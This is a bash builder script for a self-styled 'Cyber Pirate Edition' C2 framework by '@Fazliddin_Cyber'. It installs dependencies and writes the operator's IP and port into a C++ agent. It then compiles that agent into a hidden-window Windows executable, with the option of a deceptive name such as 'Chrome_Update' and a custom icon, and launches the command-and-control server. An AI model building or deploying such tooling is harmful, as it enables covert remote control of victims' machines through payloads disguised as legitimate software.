#!/bin/bash

# Ensure we are in the script's directory
cd "$(dirname "$0")"

# ==========================================
# Takhirov Fazliddin C2 Framework
# Universal Setup & Configuration Script
# ==========================================

# Colors
GREEN='\033[0;32m'
BLUE='\033[0;34m'
RED='\033[0;31m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
NC='\033[0m'

clear
echo -e "${RED}"
echo "                uuuuuuu"
echo "             uu\$\$\$\$\$\$\$\$\$\$\$uu"
echo "          uu\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$uu"
echo "         u\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$u"
echo "        u\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$u"
echo "       u\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$u"
echo "       u\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$\$u"
echo "       u\$\$\$\$\$\$\"   \"\$\$\$\"   \"\$\$\$\$\$\$u"
echo "       \"\$\$\$\$\"      u\$u       \$\$\$\$\""
echo "        \$\$\$u       u\$u       u\$\$\$"
echo "        \$\$\$u      u\$\$\$u      u\$\$\$"
echo "         \"\$\$\$\$uu\$\$\$   \$\$\$uu\$\$\$\$\""
echo "          \"\$\$\$\$\$\$\$\"   \"\$\$\$\$\$\$\$\""
echo "            u\$\$\$\$\$\$\$u\$\$\$\$\$\$\$u"
echo "             u\$\"\$\"\$\"\$\"\$\"\$\"u"
echo "  uuu        \$\$u\$ \$ \$ \$ \$u\$\$       uuu"
echo " u\$\$\$\$        \$\$\$\$\$u\$u\$u\$\$\$       u\$\$\$\$"
echo "  \$\$\$\$\$uu      \"\$\$\$\$\$\$\$\$\$\"     uu\$\$\$\$\$\$"
echo "u\$\$\$\$\$\$\$\$\$\$\$uu    \"\"\"\"\"    uuuu\$\$\$\$\$\$\$\$\$\$"
echo "\$\$\$\$\"\"\"\$\$\$\$\$\$\$\$\$\$uuu   uu\$\$\$\$\$\$\$\$\$MM\"\$\$\$\""
echo " \"\"\"      \"\"\$\$\$\$\$\$\$\$\$\$\$uu \"\"\$\"\"\""
echo "           uuuu \"\"\$\$\$\$\$\$\$\$\$\$uuu"
echo "  u\$\$\$uuu\$\$\$\$\$\$\$\$\$uu \"\"\$\$\$\$\$\$\$\$\$\$\$uuu\$\$\$"
echo "  \$\$\$\$\$\$\$\$\$\$MM\"\"           \"\"\$\$\$\$\$\$\$\$\$\$\$"
echo "   \"\$\$\$\$\$\"                      \"\"\$\$\$\$\"\""
echo "     \$\$\$\"                         \$\$\$\$\""
echo -e "${NC}"
echo -e "${GREEN}"
echo "████████╗ █████╗ ██╗  ██╗██╗  ██╗██╗██████╗  ██████╗ ██╗   ██╗"
echo "╚══██╔══╝██╔══██╗██║ ██╔╝██║  ██║██║██╔══██╗██╔═══██╗██║   ██║"
echo "   ██║   ███████║█████╔╝ ███████║██║██████╔╝██║   ██║██║   ██║"
echo "   ██║   ██╔══██║██╔═██╗ ██╔══██║██║██╔══██╗██║   ██║╚██╗ ██╔╝"
echo "   ██║   ██║  ██║██║  ██╗██║  ██║██║██║  ██║╚██████╔╝ ╚████╔╝ "
echo "   ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚═╝  ╚═╝ ╚═════╝   ╚═══╝  "
echo "                                                              "
echo "███████╗ █████╗ ███████╗██╗     ██╗██████╗ ██████╗ ██╗███╗   ██╗"
echo "██╔════╝██╔══██╗╚══███╔╝██║     ██║██╔══██╗██╔══██╗██║████╗  ██║"
echo "█████╗  ███████║  ███╔╝ ██║     ██║██║  ██║██║  ██║██║██╔██╗ ██║"
echo "██╔══╝  ██╔══██║ ███╔╝  ██║     ██║██║  ██║██║  ██║██║██║╚██╗██║"
echo "██║     ██║  ██║███████╗███████╗██║██████╔╝██████╔╝██║██║ ╚████║"
echo "╚═╝     ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝╚═════╝ ╚═════╝ ╚═╝╚═╝  ╚═══╝"
echo -e "${NC}"

echo -e "${RED}    [☠️ CYBER PIRATE EDITION ☠️]${NC}"
echo -e "${YELLOW}    [+] Developer: @Fazliddin_Cyber${NC}"
echo -e "${YELLOW}    [+] C2 Framework Version 2.0${NC}"
echo ""

# ------------------------------------------
# 1. Check Dependencies
# ------------------------------------------
echo -e "${BLUE}[1/4] Checking System Dependencies...${NC}"

# Check Python3
if ! command -v python3 &> /dev/null; then
    echo -e "${RED}[!] python3 is not installed.${NC}"
    exit 1
fi

# Check PIP
if ! command -v pip &> /dev/null; then
    echo -e "${RED}[!] pip is not installed. Installing...${NC}"
    sudo apt-get update &> /dev/null
    sudo apt-get install -y python3-pip &> /dev/null
fi

# Install Python Requirements
echo -e "   [*] Installing Python libraries..."
pip install flask flask-socketio eventlet &> /dev/null

# Check MinGW
if ! command -v x86_64-w64-mingw32-g++ &> /dev/null; then
    echo -e "${RED}[!] MinGW compiler not found.${NC}"
    echo -e "   [*] Installing MinGW-w64 (This may take a moment)..."
    sudo apt-get update &> /dev/null
    sudo apt-get install -y mingw-w64 &> /dev/null
else
    echo -e "${GREEN}   [+] MinGW compiler detected.${NC}"
fi

# ------------------------------------------
# 2. Configuration
# ------------------------------------------
echo -e "\n${BLUE}[2/4] Configuration${NC}"

# Get Local IP
DEFAULT_IP=$(hostname -I | cut -d' ' -f1)
[ -z "$DEFAULT_IP" ] && DEFAULT_IP="127.0.0.1"

while true; do
    read -p "   [?] C2 Server IP Address (Your IP) [$DEFAULT_IP]: " C2_IP_INPUT
    if [ -z "$C2_IP_INPUT" ]; then
        C2_IP=$DEFAULT_IP
    else
        C2_IP=$C2_IP_INPUT
    fi

    if [ -z "$C2_IP" ]; then
         echo -e "${RED}   [!] Iltimos, server IP manzilini kiriting!${NC}"
    else
         break
    fi
done

while true; do
    read -p "   [?] Agent Connection Port [4444]: " C2_PORT_INPUT
    if [ -z "$C2_PORT_INPUT" ]; then
        C2_PORT=4444
    else
        C2_PORT=$C2_PORT_INPUT
    fi
    
    if [ -z "$C2_PORT" ]; then
        echo -e "${RED}   [!] Iltimos, portni kiriting!${NC}"
    else
        break
    fi
done

while true; do
    read -p "   [?] Web Interface Port [5000]: " WEB_PORT_INPUT
    if [ -z "$WEB_PORT_INPUT" ]; then
        WEB_PORT=5000
    else
        WEB_PORT=$WEB_PORT_INPUT
    fi

    if [ -z "$WEB_PORT" ]; then
         echo -e "${RED}   [!] Iltimos, web portni kiriting!${NC}"
    else
         break
    fi
done

# Get Payload Name
read -p "   [?] Payload fayl nomi (masalan: Chrome_Update) [Agent]: " PAYLOAD_INPUT
PAYLOAD_NAME=${PAYLOAD_INPUT:-Agent}
# Ensure .exe extension
if [[ ! "$PAYLOAD_NAME" == *.exe ]]; then
    PAYLOAD_NAME="${PAYLOAD_NAME}.exe"
fi

# Get Icon Path
read -p "   [?] Ikonka (.ico) fayl manzili (bo'sh bo'lsa ikonkasiz) []: " ICON_PATH

echo -e "   [*] Applying configuration..."

# Patch C++ Agent (src/main.cpp)
sed -i "s/#define C2_SERVER \".*\"/#define C2_SERVER \"$C2_IP\"/" src/main.cpp
sed -i "s/#define C2_PORT .*/#define C2_PORT $C2_PORT/" src/main.cpp

# Patch Python Server (c2_server.py)
sed -i "s/server.bind(('0.0.0.0', [0-9]*))/server.bind(('0.0.0.0', $C2_PORT))/" c2_server.py
sed -i "s/port=[0-9]*, debug/port=$WEB_PORT, debug/" c2_server.py
sed -i "s/Interface starting on http:\/\/0.0.0.0:[0-9]*/Interface starting on http:\/\/0.0.0.0:$WEB_PORT/" c2_server.py

# ------------------------------------------
# 3. Compilation
# ------------------------------------------
echo -e "\n${BLUE}[3/4] Building Agent payload...${NC}"

EXE_NAME="$PAYLOAD_NAME"
RESOURCE_OBJ=""

# Handle Icon if provided
if [ -n "$ICON_PATH" ] && [ -f "$ICON_PATH" ]; then
    echo -e "   [*] Adding icon: $ICON_PATH"
    echo "MAINICON ICON \"$ICON_PATH\"" > resource.rc
    x86_64-w64-mingw32-windres resource.rc -O coff -o resource.res
    RESOURCE_OBJ="resource.res"
fi

echo -e "   [*] Compiling Windows Payload ($EXE_NAME)..."
x86_64-w64-mingw32-g++ -O3 -s -static -mwindows src/main.cpp $RESOURCE_OBJ -o "$EXE_NAME" -lws2_32 -lwininet -ladvapi32 -lshell32 -liphlpapi

# Cleanup temporary resource files
rm -f resource.rc resource.res

if [ -f "$EXE_NAME" ]; then
    echo -e "${GREEN}   [+] Payload Generated: $(pwd)/$EXE_NAME${NC}"
else
    echo -e "${RED}[!] Compilation Failed.${NC}"
    exit 1
fi

# ------------------------------------------
# 4. Finalization
# ------------------------------------------
echo -e "\n${GREEN}[4/4] Setup Complete!${NC}"
echo -e "=================================================="
echo -e "   ${YELLOW}Web C2 Panel:${NC}   http://localhost:$WEB_PORT"
echo -e "   ${YELLOW}Payload:${NC}        $EXE_NAME"
echo -e "=================================================="

echo -e "\n${CYAN}Start C2 Server? (y/n)${NC}"
read -r START_NOW

if [[ "$START_NOW" =~ ^[Yy]$ ]]; then
    echo -e "\n[*] Cleaning up old processes..."
    fuser -k $WEB_PORT/tcp &> /dev/null
    fuser -k $C2_PORT/tcp &> /dev/null
    sleep 1
    echo -e "[*] Starting Server..."
    python3 c2_server.py
else
    echo -e "\n[*] Run 'python3 c2_server.py' to start later."
fi
